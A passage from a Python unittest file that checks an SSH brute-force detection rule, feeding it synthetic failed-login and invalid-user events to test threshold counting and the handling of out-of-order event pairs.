        # 1 Invalid user + 4 Failed password in same session = 4 attempts (Invalid user paired with first Failed password)
        self.assertIsNone(ssh_rule.evaluate(base_ev(0, "ssh_invalid_user", 0)))
        self.assertIsNone(ssh_rule.evaluate(base_ev(1, "ssh_login_failure", 1)))
        self.assertIsNone(ssh_rule.evaluate(base_ev(2, "ssh_login_failure", 5)))
        self.assertIsNone(ssh_rule.evaluate(base_ev(3, "ssh_login_failure", 9)))
        self.assertIsNone(ssh_rule.evaluate(base_ev(4, "ssh_login_failure", 13)))
        # 5th attempt (distinct Failed password in same session) MUST trigger
        res = ssh_rule.evaluate(base_ev(5, "ssh_login_failure", 17))
        self.assertIsNotNone(res)
        self.assertEqual(res.evidence["failure_count"], 5)

        # Standalone invalid-user events across sessions (no Failed password line) still count once each
        ssh_rule2 = LinuxSSHBruteForceRule(failure_threshold=3, window_seconds=60, clock=_fixed_clock())
        self.assertIsNone(ssh_rule2.evaluate(base_ev(10, "ssh_invalid_user", 0, pid=9001, port=41001)))
        self.assertIsNone(ssh_rule2.evaluate(base_ev(11, "ssh_invalid_user", 2, pid=9002, port=41002)))
        res2 = ssh_rule2.evaluate(base_ev(12, "ssh_invalid_user", 4, pid=9003, port=41003))
        self.assertIsNotNone(res2)
        self.assertEqual(res2.evidence["failure_count"], 3)

    def test_21_openssh_pair_out_of_order_counted_once(self):
        # If Failed password arrives before Invalid user for the same attempt, still count once.
        ssh_rule = LinuxSSHBruteForceRule(failure_threshold=2, window_seconds=60, clock=_fixed_clock())
        ts_early = (BASE_TIME + timedelta(seconds=1)).isoformat()
        ts_late = (BASE_TIME + timedelta(seconds=2)).isoformat()
        fail_ev = {
            "event_id": "ooo-fail-1",
            "timestamp": ts_late,
            "agent_id": "test-agent-ubuntu",
            "hostname": "test-ubuntu",
            "os": "Linux",
            "username": "nobody2",
            "source_ip": "127.0.0.1",
            "severity": "medium",
            "evidence": {
                "process": "sshd-session",
                "pid": 7777,
                "auth_status": "failed",
                "event_subtype": "ssh_login_failure",
                "port": 44444,
            },
        }
        inv_ev = {
            "event_id": "ooo-inv-1",
            "timestamp": ts_early,
            "agent_id": "test-agent-ubuntu",
            "hostname": "test-ubuntu",
            "os": "Linux",
            "username": "nobody2",
            "source_ip": "127.0.0.1",
            "severity": "medium",
            "evidence": {
                "process": "sshd-session",
                "pid": 7777,
                "auth_status": "failed",
                "event_subtype": "ssh_invalid_user",
                "port": 44444,
            },
        }
        self.assertIsNone(ssh_rule.evaluate(fail_ev))
        # Out-of-order companion Invalid user must NOT push count from 1 to 2
        self.assertIsNone(ssh_rule.evaluate(inv_ev))


if __name__ == "__main__":
    unittest.main()
